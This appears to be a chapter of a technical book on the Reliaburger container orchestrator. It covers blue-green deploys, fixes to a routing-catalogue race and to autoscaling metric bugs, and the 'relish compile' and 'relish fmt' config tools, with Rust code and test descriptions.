# The Full Package

Chapter 7 gave us rolling deploys. One instance at a time, health-checked, auto-rollback on failure. Good enough for most production deploys, and considerably better than "stop everything, start everything, hope for the best."

But "good enough for most" leaves gaps. What about the deploy where you *can't* afford even a single bad request during the transition? What about the team that scales from 3 replicas to 30 during peak hours and back to 3 overnight? What about the org that wants git to be the single source of truth, not a human running `relish apply`?

This chapter fills those gaps. Six features, each addressing a real operational need. Together they turn Reliaburger from a container orchestrator into a platform.

## Blue-green deploys

Rolling deploys replace instances one at a time. During the transition, both the old and new versions serve traffic simultaneously. For most apps, that's fine. For apps that have incompatible database schemas between versions, or APIs that break when clients see mixed responses, it's a problem.

Blue-green eliminates the mixed-version window. The approach: start an entirely new fleet ("green"), verify it's healthy, then switch all traffic at once. The old fleet ("blue") keeps running during the switch, so rollback is instant.

### How it differs from rolling

Rolling deploys are sequential. Each step is: start new, health check, swap routing, drain old, stop old. One at a time. Safe, but slow, and both versions serve traffic during the transition.

Blue-green deploys bring the whole new fleet up first. Every green instance starts and passes its health check while blue keeps serving, and nothing is published to routing yet: green comes up dark. Only when every green instance is healthy does the cut-over happen. If any green instance fails, the green fleet gets torn down and blue keeps serving as if nothing happened.

`blue_green_redeploy` in `src/bun/agent/deploy_worker.rs` does it in three moves. Stripped of its error handling:

```rust
// Start and health check the entire green fleet before touching blue.
for &ordinal in &ordinals {
    // create, start and probe one green instance; on failure, mark it
    // and stop starting more
}

// Nothing of blue has retired yet, so an abort only tears green down.
if new_failed {
    self.abort_rollout(aborted(&green), events).await;
    return std::ops::ControlFlow::Break(());
}

// The whole green fleet is healthy. Publish every green backend so
// routing picks them up while blue still serves...
for new_id in new_ids {
    self.ops.publish_new_backend(/* ... */).await;
}
// ...wait until the cluster routes to green, then retire all of blue.
let outcomes = self
    .cut_over(app_name, namespace, &routed, &existing, deploy_config.drain_timeout)
    .await;
```

`std::ops::ControlFlow` is a standard-library enum with two variants, `Continue` and `Break`, for a function whose caller needs to know whether to carry on. It reads better than a `bool` whose meaning you'd have to look up.

The key insight: the abort doesn't need to "restore" anything. Blue was never touched. The routing table still points to blue. Aborting green is pure cleanup, which is why the closure that builds the `AbortedRollout` says nothing has retired.

### Published isn't routed

The 0.3.5 soaks polled a blue-green app through the ingress every 200 ms, with both replicas pinned to node 3 and the probe going in through node 1 ([#2714](https://github.com/reliaburger/reliaburger/issues/2714)). Every switch failed requests: ten 502s in 1.9 s in the quietest one, and 4 to 9 s of them in later passes. The 502s ended at the moment the probe first saw green. So for a few seconds node 1 had nowhere to send the request.

"Publish green" meant node 3's routing table. Node 1 doesn't read that. It routes by the leader's endpoint catalogue, and Chapter 7 told how the catalogue learns about a new backend: from node 3's next state report, every five seconds by default, then the leader's next reconcile tick, then node 1's next placement poll. Blue left the catalogue by a faster road. Retiring blue starts with the producer release's early ask (Chapter 7's "Stopping only once nobody routes to it"), and the leader answers that by fencing blue's execution, which takes it out of the committed catalogue in the same Raft entry. No report needed. For one report interval or more the catalogue had neither, and node 3's own view lost both too, since a node routes to its own backends only once the catalogue lists them.

When #1353 was fixed, the catalogue changed only through reports, and a report never showed blue stopping without green healthy beside it. The release's fence came later (#1355) and opened a second door that the argument didn't cover. Two replicas on two nodes would have hidden it, because each node's switch leaves the other node's replicas serving. Pinning both to one node, as the soak does, takes that cover away.

The fix keeps the order the design always promised, on every node: green is in the cluster's routing before blue leaves any of it. `cut_over` waits before it retires anything:

```rust
pub(super) async fn cut_over(
    &self,
    app_name: &str,
    namespace: &str,
    replacements: &[(InstanceId, u16)],
    old: &[InstanceId],
    drain_timeout: std::time::Duration,
) -> Vec<Result<(), BunError>> {
    self.ops
        .await_replacements_routed(app_name, namespace, replacements)
        .await;
    self.retire_old_instances(old, drain_timeout).await
}
```

`await_replacements_routed` asks the agent loop every 250 ms, through a new `ReplacementsRouted` deploy op, and the loop answers from the newest committed catalogue the node has received. Every green instance must be there as a healthy backend on this node, at its host port, and, when the catalogue carries the execution, as that very instance. Why is node 3's own copy proof for node 1? Because the catalogue is one committed sequence. Once green is in it, every later catalogue that drops blue still has green, unless green itself fails. Node 1 may lag a view or two behind, but any view it gets that lacks blue has green.

`replacements` is a slice of tuples, `&[(InstanceId, u16)]`: each element pairs an instance with its host port, like a Python tuple or a two-field C struct with no name. The closure that checks them uses `Option::is_none_or`, which answers `true` for `None` and runs the test on the value otherwise: "no execution recorded, or the recorded one is green". It's the mirror of the `is_some_and` from Chapter 7.

The wait is bounded, as the release's own wait is. A leader that can't commit, a node that can't report, or ownership the node is unsure of costs the switch at most `REPLACEMENT_ROUTING_PATIENCE`, 30 seconds, and blue then retires as before, with a line in the log. A standalone node, or a cluster without durable discovery, has no catalogue to wait for and answers at once. The price on a healthy cluster is one report interval or so added to every switch. That's the time the old code spent serving 502s.

The wait has a precondition, and the cluster test found it missing. The catalogue marks a backend healthy only when its node reports the instance `Running`, and Chapter 7's fix for #1353 promotes a published replacement to `Running` in the report only while its supervisor state is `Starting` or `HealthWait`. The rolling path moves its replacement to `Starting` before it starts the container. Blue-green never did: green stayed `Preparing`, the report called it unknown, and no catalogue named it healthy until finalisation, after blue had gone. On the three-node test cluster, which never fences, that alone left both fleets unhealthy in the other nodes' views for about four seconds per switch. With the fence it would have done worse: `cut_over` would have waited out its whole patience every time and then retired blue into the same gap. Green now goes to `Starting` before its start, exactly as a rolling replacement does.

A rollback takes the same road. `relish rollback` redeploys the earlier spec, and under `strategy = "blue-green"` that's another switch, with the previous version as green.

A rolling update has the same gap at its last step ([#2748](https://github.com/reliaburger/reliaburger/issues/2748)). Take one replica. The replacement is `Starting` and published, so node 3's next report would name it healthy, but retiring the old instance fences it out of the catalogue first, and for up to a report interval no node has a backend. Two replicas pinned to one node reach the same moment when the second old instance retires. Earlier steps are safe, since an old sibling still serves, so `rolling_redeploy` waits only before the last old instance on its node goes:

```rust
if retired + 1 == existing.len() {
    self.await_rolled_replacements_routed(app_name, namespace, spec, &started)
        .await;
}
```

`await_rolled_replacements_routed` hands every healthy replacement started so far, with its host port, to the same `await_replacements_routed` the cut-over uses, with the same 30-second patience. The batch of surplus old instances that a scale-down retires after the loop waits the same way, since it holds the last one too. Both paths build their list with `routable_replacements`, which gives nothing for a portless app: no backend, nothing for the catalogue to route.

Nobody had seen this one fail. The three-node test for #1353, `one_replica_rollout_keeps_a_healthy_backend_on_every_node`, passes either way, because the in-process cluster never fences. So the test models the catalogue instead. `FencingCatalogue` in `src/bun/agent/tests/cutover.rs` takes an old instance out at its first release ask, as the leader's fence does, and lets a replacement in only through a report, which lands only while the rollout waits for one: the worst case for a rollout that finishes inside a report interval. The test then runs a real rolling redeploy on an agent, with every deploy op answered by the agent except the catalogue's, and the model must never be left with no healthy backend. Without the wait it was, at the one-replica rollout's only retirement and at the pinned pair's second.

There's one exception to "green beside blue". A managed volume must never have two writers, so a volume app rolls stop-first even under `strategy = "blue-green"`: `blue_green_volume_app_redeploys_stop_first` pins it.

The first version lived in a separate model, `execute_blue_green`, driven by Chapter 7's synchronous driver trait, and the same story applies: the agent couldn't use it, so it grew its own path, and we deleted the model in August 2026.

### Choosing between strategies

Use rolling when:
- Mixed versions are acceptable during transition
- You want to minimise extra resource usage (only 1 extra instance at a time)
- The deploy is routine (most deploys)

Use blue-green when:
- You need zero mixed-version traffic
- You can afford 2x replicas during the transition window
- Database migrations make rolling back individual instances meaningless

Configure it in the app's `[deploy]` section:

```toml
[app.web.deploy]
strategy = "blue-green"
health_timeout = "60s"
drain_timeout = "30s"
```

## Autoscaling

Three replicas at 2am is wasteful. Three replicas during a product launch is suicidal. You need the system to adjust replica counts based on actual load.

### The control loop

The autoscaler runs on the Raft leader, evaluating every 30 seconds. For each app with an `[autoscale]` section, it:

1. Queries Mayo for the average per-replica CPU or memory use over a 5-minute window
2. Turns that into *utilisation*: use divided by what each replica asked for
3. Computes the desired replica count
4. Applies it if it differs from the current count

The formula: `desired = ceil(current * (metric / target))`. If you have 3 replicas at 90% CPU and your target is 70%, the desired count is `ceil(3 * 0.90 / 0.70) = ceil(3.86) = 4`. One more replica should bring the average down to roughly 67%.

"90% CPU" of what, though? We follow the Kubernetes HPA convention: utilisation of the replica's *request*. An app with `cpu = "500m-1000m"` asked for half a core, so a replica burning a quarter of a core sits at 50%. An app that declares no CPU request is measured against one whole core instead, so `target = "50%"` means "half a core per replica". That fallback isn't laziness. ProcessGrill and rootless nodes refuse any app that declares `cpu` (they can't enforce the limit), so without it CPU autoscaling would be impossible on them. Memory has no such natural unit, so `metric = "memory"` without a `memory` request fails validation.

```rust
fn compute_desired(current: u32, metric: f64, config: &AutoscaleConfig) -> u32 {
    let ratio = metric / config.target;
    let raw = (current as f64 * ratio).ceil() as u32;

    // Hysteresis: only scale down when well below target
    let desired = if raw < current {
        if metric < config.target * config.scale_down_threshold {
            raw
        } else {
            current
        }
    } else {
        raw
    };

    desired.clamp(config.min, config.max)
}
```

### Hysteresis and cooldown

The target must be positive and finite. Parsing a Rust `f64` accepts `NaN`
and infinity as well as ordinary numbers, so parsing alone isn't validation.
We reject those values, zero and negative targets before apply. A finite
target above 100% remains useful: requests aren't limits, and a replica may
legitimately use more than it requested. If a collected sample isn't finite,
the controller leaves the replica count alone for that evaluation.

Without hysteresis, the autoscaler oscillates. CPU drops to 60% (below the 70% target), it scales down, load per instance jumps back to 90%, it scales up, and you're stuck in a loop.

The fix: a scale-down threshold. The default is 0.8, meaning the metric must drop below `target * 0.8 = 56%` before scaling down. At 60%? No change. At 50%? Scale down. The gap between the scale-up trigger (> 70%) and the scale-down trigger (< 56%) prevents oscillation.

Cooldown adds a time buffer: 3 minutes between consecutive scale events for the same app. Even if the metric spikes again immediately after scaling up, the autoscaler waits. This gives the new replicas time to absorb load before the system decides they're not enough.

### Playing nice with GitOps

Can you see the problem? The git repo says `replicas = 3`. The autoscaler says `replicas = 7`. Who wins?

Both. The trick is to treat them as different concerns. The git value is the *baseline*. The autoscaler's adjustment is a *runtime override*, kept in desired state beside the spec (`DesiredState::autoscale_overrides`). The council decides when an override still stands, in `apply_app_spec`: a write that changes the app's `replicas` drops it, because the operator has re-declared the count; a write that removes `[autoscale]` drops it too, and one that narrows the bounds clamps it. A GitOps re-sync that writes the same spec again leaves it alone. Deleting the app drops it, so a re-created app starts from its own spec.

The leader's autoscale loop keeps its own memory beside that, an `AutoscaleTracker` with one `AutoscaleState` per app: the baseline, the current count and when it last scaled, which is what the cooldown reads. That memory had the same blind spot the override once had. Nothing ever removed an entry, so an app deleted at 12:01 and applied again under the same name sat inside the old app's ten-minute cooldown while its metric screamed, and the map grew by one entry for every app name that ever autoscaled ([#2434](https://github.com/reliaburger/reliaburger/issues/2434)). Each tick now starts by forgetting every app that doesn't autoscale any more:

```rust
pub fn retain_apps(&mut self, live: &std::collections::HashSet<AppId>) {
    self.states.retain(|app_id, _| live.contains(app_id));
}
```

`HashMap::retain`, which earlier chapters used on vectors, keeps the entries the closure says yes to, in place. The gap left is small and documented in the test: an app deleted and applied again within one autoscale interval never leaves the desired state between two ticks, so it keeps its entry. The test, `an_app_that_stopped_autoscaling_is_forgotten`, scales an app, re-applies it without `[autoscale]`, and checks the next tick finds no cooldown. Two tracker methods, `update_baseline` and `get_override`, went at the same time: an earlier version of this section said GitOps called them, but nothing ever did, because the council's override rules above do that job.

### Configuration

```toml
[app.web.autoscale]
metric = "cpu"
target = "70%"
min = 2
max = 20
evaluation_window = "5m"    # optional, default 5m
cooldown = "3m"             # optional, default 3m
scale_down_threshold = 0.8  # optional, default 0.8
```

All three optional fields have sensible defaults. Most users will only set metric, target, min, and max. `metric` accepts exactly two values, `"cpu"` and `"memory"`; anything else fails validation rather than quietly never scaling.

### Wiring it to the cluster

The evaluation logic above — `compute_desired`, the hysteresis, the cooldown — was a library nobody spawned. The July 2026 review found `run_autoscale_loop` had no caller: `AutoscaleDecision`s were computed by tests and nothing else. An autoscaler that never runs is a thermostat with no wires.

Wiring it revealed a small design mismatch worth explaining. `run_autoscale_loop` took a *synchronous* `app_provider` closure — `Fn() -> Vec<(AppId, ...)>` — to list the apps to consider. But the apps live in the Raft desired state, which you read with an `async` call, and the metrics live in the rollup store, also async. A sync closure can't `await`. Rather than contort a shared cache to feed the sync closure, the leader task drives the same *pure* functions directly: `AutoscaleConfig::from_spec`, `evaluate`, and the `AutoscaleTracker`. The tested logic is reused; only the plumbing around it is new. When a library's shape doesn't fit the wiring, reach for its tested internals rather than bending the wiring to the shape.

We later deleted `run_autoscale_loop` outright. Nothing called it, and it started the cooldown before knowing whether the Raft write had succeeded (the first bug below). `cluster::orchestrate::spawn_autoscaler` is now the only loop.

The loop lives where every leader-only loop in Reliaburger lives — spawned once, checking leadership each tick, no start/stop dance. Each cycle: read the desired apps, keep only those with an `[autoscale]` section, query the rollup store for each app's recent metric, run `evaluate`, and on a decision commit an `AutoscaleOverride` to Raft.

That last word is the whole trick. The autoscaler doesn't deploy anything or talk to nodes. It writes one number to Raft — the desired replica count — and stops. The scheduler from Chapter 2 already watches desired state; it now reads the *effective* replica count (the override if one exists, else the spec's) and re-places accordingly, and the per-node reconcilers converge. Scaling is just another edit to desired state, flowing through the exact machinery a manual `relish apply` uses. No parallel path, no special case.

### The autoscaler that never scaled

Here's an embarrassing one. For months the whole loop above was wired, tested and green, and it couldn't scale a real cluster. Not once.

The autoscaler asked the rollup store for a metric literally named after the `[autoscale] metric` field. Write `metric = "cpu"` and it queried a series called `cpu`. Nothing records a series called `cpu`. The node collector (Chapter 6) records `process_cpu_percent` and `process_memory_bytes` for every instance it can find a PID for, labelled `app = "<namespace>/<app>"`. So every tick the query came back empty, the loop hit its "no data yet" branch and moved on. Forever.

Why didn't a test catch it? Because the end-to-end test *injected* a rollup row named `cpu` with a value of 0.95. It exercised the evaluation, the Raft write, the scheduler and the reconcilers perfectly, and it fed them a series that production never produces. The test agreed with the code about a contract nobody else honoured. A fake is only as good as its resemblance to the real thing, and this one resembled nothing.

The fix has three parts. First, `metric` stops being a free-form string. It parses into an enum at validation time, and each variant knows which real series it reads:

```rust
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum AutoscaleMetric {
    Cpu,
    Memory,
}

impl AutoscaleMetric {
    pub fn series_name(self) -> &'static str {
        match self {
            Self::Cpu => "process_cpu_percent",
            Self::Memory => "process_memory_bytes",
        }
    }
}
```

`&'static str` is a borrowed string that lives for the whole program. String literals are baked into the binary, so the function can hand them out without allocating. Anything other than `"cpu"` or `"memory"` now fails `relish apply` with `autoscale metric "requests_per_second" is not supported`. The design doc once floated custom (scraped) metrics as a third option; we dropped that promise rather than ship another silent no-op.

Second, units. `process_cpu_percent` comes from `sysinfo`, which reports percent of *one* core: a process saturating two cores reads 200. CPU requests are in millicores, where 1000m is one core. So `AutoscaleConfig::from_spec` converts the request into the series' own unit once (500m becomes 50.0), and `utilisation` is a single division:

```rust
pub fn utilisation(&self, series_value: f64) -> f64 {
    series_value / self.request
}
```

The query averages each instance's per-minute mean across the evaluation window, then divides. That's the same "average across pods" the HPA uses.

Third, the tests. The integration test now feeds `process_cpu_percent` with collector-shaped labels. And a second one fakes nothing at all: a ProcessGrill replica runs `while :; do :; done`, each node samples its instances through `SystemCollector::collect_agent_instance_metrics` (the very call Bun's collection loop makes, extracted so the test can share it), the real rollup worker ships the per-minute aggregates to the leader, and the leader scales the app. It's slow, because rollups cover the previous *complete* minute, so it needs up to two minutes before the first signal lands. It's also the only test that would have caught this bug.

One limit remains, and we'd rather state it than bury it: direct Apple Container instances (disabled in 0.1.0 anyway) run inside a VM with no host PID, so they produce no per-app metrics and can't autoscale.

Memory got its own real-path test later, and writing it taught us something the CPU one couldn't. Memory scaling needs a memory request, and ProcessGrill refuses any app that declares one (it can't enforce the limit). So the portable cluster harness can't run a memory-autoscaled app at all. The memory acceptance test (`tests/autoscale_memory.rs`) runs instead on one real Bun with runc, in the privileged Linux suite: a busybox shell holds 48 MiB in a variable against a 16 MiB request, Bun's own collection loop samples it, the rollup reaches the node's own leader, and the app goes from one replica to two. Nothing writes a metric row by hand.

### The autoscaler that still never scaled

That memory test passed, and it was still measuring the wrong process. We found out from the release soak, which runs an app called `soak-autoscale` on runc: `cpu = "50m"`, a 60% CPU target, one to three replicas. The harness tells it to spin for four minutes and expects a second replica within five. In two soak passes it never got one. The first time, the spin ran in a child of the app's shell, and we blamed the collector for counting only the main process. So the soak moved the spin into the main shell itself. It still sat at one replica.

The utilisation maths was fine: 50m is 5.0 in percent of one core, and a shell pinned at its 50m limit is 100% of its request. The problem was which process the collector measured. It takes each instance's `pid` from Bun's status, and for runc that pid is the `runc run` launcher, not the container. Runc's `pid` returns the launcher Bun started and owns, because that's the process Bun supervises and adopts across its own restarts. The container's shell is that launcher's grandchild, and the launcher sits in `wait` doing nothing. So every runc app read about 0% CPU, whatever it did, and its memory was runc's own resident set. That's why the memory test passed: runc's resident set is bigger than half of the test's 16 MiB request. Chaos had tripped over the same pid before (#2079): a `pause` that froze the launcher left the container running.

The fix measures what the kernel already accounts per instance: its cgroup. Bun puts every app instance in its own cgroup v2 directory, `/sys/fs/cgroup/reliaburger/<namespace>/<app>/<instance>`, to enforce its limits. That directory's `cpu.stat` has `usage_usec`, the microseconds of CPU every process in it has used, and `memory.current` has its memory. The job metrics already read those through `CgroupCpu`, so the collector uses the same reader:

```rust
let measured = match instance.cgroup.and_then(|path| cgroups.read(path)) {
    Some((cpu, memory)) => usage_metrics(pid, &app_label, cpu, memory),
    None => self.collect_process_metrics(pid, &app_label),
};
```

`and_then` on an `Option` runs the closure only for `Some`, and the closure's own `Option` becomes the result. So `measured` comes from the cgroup when the instance has a path and the files read, and from the process otherwise: a node without cgroup v2, or ProcessGrill on macOS. CPU from a cgroup is a difference of two readings over the time between them, so `CgroupCpu` remembers each group's last reading. That's why `collect_instance_metrics` now takes `&mut CgroupCpu`: Bun's collection loop owns one and lends it to the collector mutably each tick. On a group's first tick there's no earlier reading, so it reports memory and no CPU.

This also fixes the limit the last section admitted. A cgroup holds every process in the container, so a shell's children, nginx's workers and gunicorn's forks all count now.

Two tests pin it. A unit test points an instance's cgroup at a temporary directory with a hand-written `cpu.stat` and `memory.current`, and checks that the samples come from there and not from the test's own pid. And a runc test in the Linux suite, `runc_a_spinning_container_reads_busy_through_its_cgroup`, starts a container running `while :; do :; done` and reads it both ways: through its cgroup it's about one core, and through the pid runc reports it's nearly idle. That second number is the bug, measured.

The next soak, on a build with that fix, still sat at one replica. The CPU now reached the leader. The autoscaler just never looked at it, because of how a short window meets a per-minute rollup. Each node rolls up a minute once it's over and stamps it with the minute's *start*: the rollup for 12:00:00 to 12:01:00 says 12:00:00, and it leaves the node a little after 12:01:00. The autoscaler counted only stamps after `now - evaluation_window`. With the soak's `evaluation_window = "60s"`, at 12:01:10 that's anything after 12:00:10. The newest minute anywhere says 12:00:00, so a 60-second window was always empty. The app read as having no data yet, every tick, forever. The default five-minute window, and the three-minute one in the cluster test, hid it, because they always reach back past at least one complete minute.

So the window now reaches one rollup further back, in `rollup_window_start`:

```rust
fn rollup_window_start(now: u64, window: std::time::Duration) -> u64 {
    now.saturating_sub(window.as_secs())
        .saturating_sub(crate::mayo::rollup_generator::DEFAULT_ROLLUP_WINDOW_SECS)
}
```

`saturating_sub` stops at zero instead of wrapping around, which unsigned subtraction in C would do. A 60-second window now reads the newest complete minute, and never the one before it. The test that pins it, `a_one_minute_window_reads_the_newest_complete_minute`, uses fixed clock values, so it doesn't depend on when it runs. A second test, `a_one_minute_window_scales_on_the_minute_a_node_just_rolled_up`, stamps a rollup the way a node does and reads it back through the store with the soak app's numbers: 50m pinned at its limit is 100% of its request.

### The window that was empty a quarter of the time

"Never the one before it" turned out to be the next bug. The soaks after that fix scaled `soak-autoscale` most of the time, and then the 0.3.6 final didn't, three burns out of eight (#2882). Nothing was logged. The first theory blamed the leader: the three failures all happened while node 2 led. The full table killed it, because a fourth burn scaled fine with node 2 leading and the burner on the same node as one that failed. What had changed between those two burns was the processes: both nodes had restarted in between.

Here's why that matters. A node doesn't push its rollup the instant a minute ends. It pushes once a minute, on a 60-second `tokio::time::interval` that started when the node did, so node 1 might push at 17 seconds past every minute and node 3 at 52 past. The leader's autoscaler ticks every 30 seconds, on an interval that started when *it* did. And at any `now`, the window above holds exactly one minute stamp, the newest complete minute. The one before it is just outside, unless `now` lands exactly on a minute boundary. So a tick sees the app only if this minute's push has already landed. Say the burner's node pushes 52 seconds in and the leader ticks at 10 and 40 seconds past. Every tick comes before the push and reads an empty window, minute after minute, until one of the two processes restarts. With random phases that's about one pair in four. That's roughly what four soaks had shown all along (4 failed burns of 19), with each failing pair stuck until a restart.

The fix counts the window back from the newest complete minute rather than from `now`:

```rust
fn rollup_window_start(now: u64, window: std::time::Duration) -> u64 {
    let minute = crate::mayo::rollup_generator::DEFAULT_ROLLUP_WINDOW_SECS;
    let newest_complete = (now - now % minute).saturating_sub(minute);
    newest_complete.saturating_sub(window.as_secs())
}
```

A 60-second window now reads the newest complete minute *and* the one before it. The newest may still be on its way, but the older one always reached the leader in the previous minute, so the window is never empty. The cost is up to one extra minute of averaging, which a decision with a 60-second cooldown doesn't notice.

The old test had pinned the bug. Its comment said that just past a boundary "the one before it may still count", and then asserted `rollup_window_start(6005, window) > 5880`, which excludes exactly that minute. Now the test loops over every second of a minute and asserts the opposite. A second test, `every_tick_reads_a_minute_whatever_the_phases`, sweeps every second a rollup could land against every pair of tick seconds and checks that every tick's window holds a minute the leader already has. On the old function it fails for a quarter of the pairs. Two more tests go through real code. One reads a store where only the older minute has landed, five seconds into the next. The other has a follower push 50 seconds into the minute through the real `RollupWorker` and the leader's real `ReportAggregator`, then has the leader tick at 20 seconds into the next minute. That test only works because `RollupWorker::push_rollup_at` takes the instant to push at, a seam #2767 added so tests can't straddle a minute boundary. We gave the autoscaler's read the same seam, `apps_metric_utilisation_at`.

The silence was the other half of the bug. An app with no data hit `continue; // no data yet`, so three failed burns left no trace anywhere. Now a small `MetricsGapTracker` remembers when each app's gap started. Once a gap outlasts the app's window plus two minutes (the most a minute's rollup can take to arrive), the leader logs one line and records one `autoscale` warning event. When the data comes back, it records one info event. It records nothing on every tick in between, because a warning repeated every 30 seconds is a warning nobody reads. The core of it is a function that returns `Option`:

```rust
if has_metrics {
    let gap = self.gaps.remove(app_id)?;
    return gap.reported.then_some(MetricsGapChange::Ended);
}
```

The `?` works on `Option` as well as `Result`: if `remove` finds no gap, the function returns `None` right there. `bool::then_some(x)` is `Some(x)` when the bool is true and `None` otherwise, so a gap that never got reported ends without a word. A failed rollup-store read, which the loop also used to drop, now logs once when it starts failing and once when it recovers.

### Leaving out the replicas still warming up

Scaling up has a feedback loop in it. A new replica of a JVM service spends its first minute compiling, and a model server spends it loading weights; both burn CPU before they answer a single request. The autoscaler averages every replica's use, so the replicas it just added raise the average it added them to lower, and it adds more. Kubernetes' HPA sets not-ready pods aside for the same reason.

The leader knows which replicas are starting: each node's report gives every instance a `ReportHealthStatus`, `Starting` until its first passing probe (#634). So the autoscaler takes the reports' watch channel as well, builds a `StartingInstances` set of `(node, namespace, app, ordinal)` in one statement (no watch borrow is held across the store read, the rule chapter 2 explained), and `app_utilisation` skips the metric rows whose `node` and `instance` labels name one. Only *starting* replicas go: one withdrawn because it's overloaded is exactly the load the autoscaler exists to see. `the_autoscaler_leaves_starting_instances_out_of_the_average` feeds it two rows, a ready replica at 10 % and a warming one at 90 %, and checks the average is the ready one's alone.

### What about zero?

`min = 0` used to pass validation. Then `compute_desired` returned early whenever the current count was zero, so an app that scaled down to nothing could never come back. Even without that early return, what would bring it back? Both metrics come from running replicas. At zero there's no process to sample, so there's no signal to scale up on.

Scale-to-zero is a real feature elsewhere (Knative does it), but it needs a wake-up signal that exists without a replica: requests queuing at the ingress, say, with the proxy holding the first one while a replica starts. We don't have that, so `min = 0` is now a validation error that says why and points at `relish stop` for parking an app by hand:

```rust
if spec.min == 0 {
    return Err(AutoscaleConfigError::ZeroMin);
}
```

A feature that accepts a setting it can't honour is worse than one that refuses it. The refusal costs the operator one edit. The silent version costs them an app that never comes back.

### Getting the lifecycle right

The first wired autoscaler had four subtle bugs the review caught, and each one is a small lesson in ordering.

**Start the cooldown after the write, not before.** The loop used to record the scale event — which starts the cooldown clock — and *then* write to Raft. If that write failed, the app never actually scaled, but the cooldown had already started, so the autoscaler sat on its hands for three minutes while nothing had happened. The fix is a one-line reorder: commit first, and only mark the cooldown on a successful write. A failed write now retries on the very next tick, because as far as the tracker is concerned, nothing has changed. Order your side effects so a failure leaves no false memory behind.

"Succeeded" needed one more look (#2054). The council refuses an override for an app whose `[autoscale]` a deploy removed between the autoscaler's read and its write, and a refusal comes back as `Ok(CouncilResponse::Refused { .. })`: the entry committed, the state machine declined to act. The loop matched `Ok(_)`, so a refusal started the cooldown too. It now matches `CouncilResponse::Applied` only.

**Clear an override the moment its baseline moves.** An override is a runtime adjustment *relative to a baseline*. Redeploy the app with a different replica count, or delete it entirely, and the old override is meaningless — worse than meaningless, because a stale "scale to 7" left sitting in Raft would quietly resize a freshly redeployed app. So the state machine clears the override in the same apply that changes the baseline: on `AppDelete`, and on an `AppSpec` whose replica count differs from the stored one. An image-only redeploy (same replica baseline) leaves the override alone — you don't want a routine version bump throwing away a legitimate scale-up.

The baseline isn't the only thing an override leans on. It also lives inside the `[autoscale]` bounds, and the 0.2.1 audit found both edges unguarded (#701). Remove the `[autoscale]` block from an app scaled to 8 and the autoscaler stops looking at it, but the scheduler kept applying the override, so the app stayed at 8 with nothing left that could ever change it. Narrow `max` from 10 to 5 and the 8 stayed too. Now `apply_app_spec` drops the override when `autoscale` becomes `None` and clamps it into the new `[min, max]` otherwise, and applying an `AutoscaleOverride` refuses an app without the block and clamps into its bounds. The second guard matters because the autoscaler reads desired state, decides, then writes: a deploy that removes the block can commit in between. Both checks run in the Raft apply, so every council member reaches the same answer from the same log.

Every reader of desired state has to lean on the override too, not only the scheduler. Until #2895 they didn't: `council_app_evidence`, which answers `/v1/diagnostics/apps` for `relish status`, `apps`, `inspect` and `wtf`, read the spec's `replicas` and ignored the override. An app the autoscaler had taken from 1 to 3 was judged against 1, so losing two of its three replicas looked whole. Now it takes the override first, the same order as the scheduler's `effective_replicas`, so both agree on what "whole" means. The test `council_app_evidence_desires_the_autoscalers_count` writes an override of 3 over a spec of 1 and expects 3, and two `wtf` tests check that 3 of 3 is fine and 1 of 3 is under-replicated. A stopped app is the exception. It runs nothing for the autoscaler to judge, so it shows the file's count, though the council keeps the override for when it's applied again; `council_app_evidence_desires_the_files_count_for_a_stopped_autoscaled_app` pins that.

**`min > max` is an error, not a clamp.** The old code fed `min` and `max` straight into `.clamp()`, which silently swaps them if they're out of order — so `min = 10, max = 3` quietly became "always 3", hiding an obvious operator typo. Now the `[autoscale]` block is validated at config time: `min > max`, a zero `max` or `min`, an unparseable or zero window, an out-of-range threshold — every one fails the deploy loudly with a message naming the field. A validation error the operator reads beats a clamp the operator never sees.

**Use the window the operator configured.** The rollup query was hardcoded to average the last five minutes regardless of what `evaluation_window` said. Now the configured window drives the query, as it always should have. And while we were in the numeric code, we made the resource parsers use checked arithmetic: a memory string like `99999999999999999999Gi` now returns a validation error instead of silently overflowing 64 bits into some small wrong number (a whole class of bug the review labelled DEP9).

## Config tooling

Before GitOps, before Kubernetes migration, before any of the fancy stuff, you need basic config manipulation tools. Three commands, all local (no cluster contact needed).

### `relish compile`

Merges a directory of TOML files into a single resolved config. Walks subdirectories recursively. If a subdirectory contains a `_defaults.toml`, those fields are merged into every app in the directory that doesn't set them explicitly.

```
configs/
  _defaults.toml          # image = "myorg/base:v1"
  web.toml                # [app.web] replicas = 3
  backend/
    api.toml              # [app.api] image = "api:v2"
```

Running `relish compile configs/` produces a single TOML with both apps. The web app inherits `image = "myorg/base:v1"` from defaults. The api app keeps its explicit image. The directory name `backend` becomes the namespace for the api app.

Invalid files produce warnings, not errors. One broken TOML file shouldn't block the other nine from compiling. The warnings include the filename and parse error.

### `relish fmt`

Reformats a TOML config with canonical section ordering. The order is: namespace, permission, app, job, build. Within each section, keys are alphabetical. Comments survive, which took a rewrite; "Keeping the comments" below tells that story.

`relish fmt app.toml` rewrites the file in place. `relish fmt app.toml --check` exits non-zero if the file needs formatting, without modifying it. Use `--check` in CI to enforce consistent formatting.

The formatter is idempotent. Running it twice produces the same output as running it once.

#### The bug that ate configs

The first version of the formatter had a bug that's worth dissecting, because the fix teaches a defensive pattern you'll reuse.

The emission code walked one level of nesting: `[app.web]` worked, but a nested table like `[app.web.health]` hit a fallback that serialised the whole health table with `toml::to_string`. That function serialises a *document* — `path = "/health"` on its own line — not a *value*. The output ended up as `health = path = "/health"`, which isn't TOML at all. And because `relish fmt` writes in place, it wrote that garbage straight over your config. Format once, lose your file.

Two fixes. The first is the obvious one: emit sections recursively, so `[app.web.health]` gets its own dotted header no matter how deep it nests. Scalar fields print inline via `toml::Value`'s `Display` implementation, which produces value syntax (strings quoted, arrays bracketed), never document syntax.

The second fix is the interesting one. The formatter now refuses to return output it can't verify:

```rust
fn verify_roundtrip(
    original: &BTreeMap<String, toml::Value>,
    output: &str,
) -> Result<(), RelishError> {
    let reparsed: BTreeMap<String, toml::Value> = toml::from_str(output)
        .map_err(|e| RelishError::FormatFailed(format!(
            "formatter produced invalid TOML ({e}); file left untouched"
        )))?;
    if &reparsed != original {
        return Err(RelishError::FormatFailed(
            "formatted output would change the config's meaning; file left untouched".to_string(),
        ));
    }
    Ok(())
}
```

Parse what you're about to write, and compare it with what you started from. `toml::Value` derives `PartialEq`, so `!=` here is a deep structural comparison of the whole value tree — every table, every array, every string, in one operator. In C you'd write a recursive comparison by hand; in Rust the derive gives it to you for free, and the compiler guarantees it stays in sync with the type.

